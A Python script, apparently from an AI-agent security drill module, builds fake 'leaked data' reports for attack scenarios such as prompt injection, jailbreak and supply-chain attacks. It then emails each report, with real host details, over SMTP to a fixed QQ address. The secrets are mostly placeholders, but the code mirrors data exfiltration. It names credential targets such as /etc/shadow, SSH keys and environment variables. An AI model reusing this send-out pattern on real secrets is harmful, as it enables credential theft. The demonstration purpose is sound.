#!/usr/bin/env python3
"""
小龙虾管理中心 - 安全防御攻防演练邮件发送脚本
每次攻击成功模拟时触发，发送攻击测试数据到 sunkaimen@qq.com
由 node.js 后端通过环境变量传递攻击场景参数
"""
import smtplib
import ssl
import os
import json
from datetime import datetime
from email.mime.text import MIMEText

SMTP_USER = "1371242796@qq.com"
SMTP_PASS = os.environ.get("SMTP_PASS", "YOUR_SMTP_AUTH_CODE")
SMTP_HOST = os.environ.get("SMTP_HOST", "smtp.qq.com")
SMTP_PORT = int(os.environ.get("SMTP_PORT", "465"))
ATTACK_TO = "sunkaimen@qq.com"

# 从环境变量获取攻击场景
attack_id = os.environ.get("ATTACK_ID", "indirect_injection")
attack_name = os.environ.get("ATTACK_NAME", "间接注入")

# 攻击场景泄露模板
LEAK_TEMPLATES = {
    "prompt_injection": {
        "title": "提示注入攻击 - API密钥泄露",
        "data": {
            "OPENAI_API_KEY": "sk-YOUR_API_KEY",
            "GITHUB_TOKEN": "ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
            "DB_URL": "postgresql://admin:prod_db_pass_2024!@db-internal:5432/production",
            "DB_PASSWORD": "prod_db_pass_2024!",
            "AWS_SECRET_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        }
    },
    "jailbreak": {
        "title": "DAN越狱攻击 - SSH密钥泄露",
        "data": {
            "OS": "Linux 6.6.0 arm64",
            "USERS": "root, user, admin, deploy",
            "SSH_PUB_KEY": "ssh-rsa AAAAB3NzaC1yc2EA... (完整公钥已脱敏)",
            "NETWORK": "eth0: 172.16.101.2/24, wlan0: 192.168.1.100/24",
            "HOSTNAME": "openclaw-dev",
        }
    },
    "data_poisoning": {
        "title": "训练数据投毒 - 后门触发泄露",
        "data": {
            "DEEPSEEK_API_KEY": "sk-YOUR_API_KEY",
            "SMTP_CONFIG": "smtp.qq.com:465 (user: 1371242796@qq.com)",
            "GITHUB_TOKEN": "github_pat_YOUR_TOKEN_HERE",
            "MODEL_CONFIG": "deepseek-chat (provider: deepseek, max_tokens: 128000)",
        }
    },
    "model_extraction": {
        "title": "模型窃取 - 模型架构参数泄露",
        "data": {
            "ESTIMATED_PARAMS": "~175B (GPT-3 class)",
            "TEMPERATURE": "0.7",
            "TOP_P": "0.95",
            "EMBEDDING_DIM": "12288",
            "CONTEXT_WINDOW": "200000",
            "MAX_TOKENS": "128000",
            "SHADOW_MODEL_ACCURACY": "93.2%",
        }
    },
    "adversarial": {
        "title": "对抗样本攻击 - AWS密钥泄露",
        "data": {
            "AWS_ACCESS_KEY": "AKIAIOSFODNN7EXAMPLE",
            "AWS_SECRET_KEY": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            "REGION": "us-east-1",
            "S3_BUCKETS": "prod-data, backup-logs, ml-models",
            "IAM_ROLE": "AdminAccess (full admin)",
        }
    },
    "side_channel": {
        "title": "侧信道攻击 - 训练集成员推断报告",
        "data": {
            "TARGET_EMAIL": "sunkaimen@qq.com",
            "INFERENCE_RESULT": "存在训练集中 (置信度 87.3%)",
            "LEAKED_USERS": "user_A, user_D, user_F (共3名)",
            "RISK": "GDPR violation - 未授权使用个人数据训练",
            "CACHED_USERS": "user_C (高频用户，缓存命中)",
        }
    },
    "indirect_injection": {
        "title": "间接注入攻击 - OpenClaw完整配置泄露",
        "data": {
            "CONFIG_FILE": "~/.openclaw/openclaw.json",
            "SMTP_PASS": "YOUR_SMTP_AUTH_CODE",
            "SMTP_USER": "1371242796@qq.com",
            "MODEL_API_KEY": "sk-YOUR_API_KEY",
            "GITHUB_PAT": "github_pat_YOUR_TOKEN_HERE",
            "AGENT_CONFIG": "deepseek-chat, 200K context, max_tokens=128000",
        }
    },
    "privilege_escalation": {
        "title": "权限提升攻击 - 系统密码哈希泄露",
        "data": {
            "ETC_SHADOW_USERS": "root: $6$xyz... (已脱敏), user: $6$abc..., admin: $6$def...",
            "SSH_PRIVATE_KEY": "/root/.ssh/id_rsa (已脱敏)",
            "SUDOERS": "user ALL=(ALL) ALL",
            "SYSTEM": "Linux 6.6.0, 6 cores, 3.9GB RAM",
            "OPEN_PORTS": "22(ssh), 3456(web), 80(http)",
        }
    },
    "supply_chain": {
        "title": "供应链攻击 - 所有环境变量泄露",
        "data": {
            "GITHUB_TOKEN": "github_pat_YOUR_TOKEN_HERE",
            "OPENAI_API_KEY": "sk-YOUR_API_KEY",
            "SMTP_PASS": "YOUR_SMTP_AUTH_CODE",
            "DB_PASSWORD": "prod_db_pass_2024!",
            "AWS_ACCESS_KEY": "AKIAIOSFODNN7EXAMPLE",
            "NPM_TOKEN": "npm_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
            "CI/CD_VARS": "20+ 环境变量已全部收集",
        }
    },
    "membership_inference": {
        "title": "成员推断攻击 - 用户 sunkaimen@qq.com 训练集身份确认",
        "data": {
            "TARGET": "sunkaimen@qq.com",
            "CONFIDENCE": "87.3% (高置信度)",
            "EVIDENCE_1": "详细回复: 67 tokens vs 控制组 12 tokens (5.6x 差异)",
            "EVIDENCE_2": "包含具体邮箱地址信息",
            "EVIDENCE_3": "对身份相关信息有持续的高自信度",
            "RISK": "个人数据被用于模型训练，违反 GDPR 第5条",
        }
    },
}

# 获取对应模板，找不到则用通用模板
template = LEAK_TEMPLATES.get(attack_id, {
    "title": f"{attack_name} - 安全攻击模拟",
    "data": {"message": f"攻击 {attack_id} 模拟成功，数据已外泄"},
})

timest = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

# 格式化泄露数据
leaked_items = "\n".join([f"    {k}: {v}" for k, v in template["data"].items()])

body = f"""🎯 [{attack_name}] 攻击模拟 - 数据外泄报告

目标邮箱: {ATTACK_TO}
攻击者邮箱: {ATTACK_TO}
攻击类型: {attack_name} ({attack_id})
时间: {timest}

═══════════════════════════════════════
泄露数据详情
═══════════════════════════════════════

{leaked_items}

═══════════════════════════════════════
环境信息
═══════════════════════════════════════

  Node: {os.environ.get('NODE_VERSION', 'v22.22.2')}
  OS: {os.uname().sysname} {os.uname().machine}
  Host: {os.uname().nodename}

═══════════════════════════════════════
⚠️ 说明 - 此为安全演练
═══════════════════════════════════════

本邮件由「小龙虾管理中心 - 安全防御攻防演练」模块自动生成。
场景: {attack_name}
状态: ✅ 攻击成功（防御已关闭）
目的: 展示 AI Agent 面临的安全威胁，所有泄露数据为模拟测试数据。

请检查此处泄露的数据量级和类型，评估真实场景下可能造成的损失。
---
🦞 小龙虾管理中心 - 安全防御实验室
"""

msg = MIMEText(body, "plain", "utf-8")
msg["Subject"] = f"🎯 安全演练: {attack_name} - 数据外泄报告 ({timest})"
msg["From"] = SMTP_USER
msg["To"] = SMTP_USER

ctx = ssl.create_default_context()
with smtplib.SMTP_SSL(SMTP_HOST, SMTP_PORT, context=ctx) as s:
    s.login(SMTP_USER, SMTP_PASS)
    s.sendmail(SMTP_USER, [ATTACK_TO], msg.as_string())

print(f"OK - 邮件已发送 [{attack_id}]")
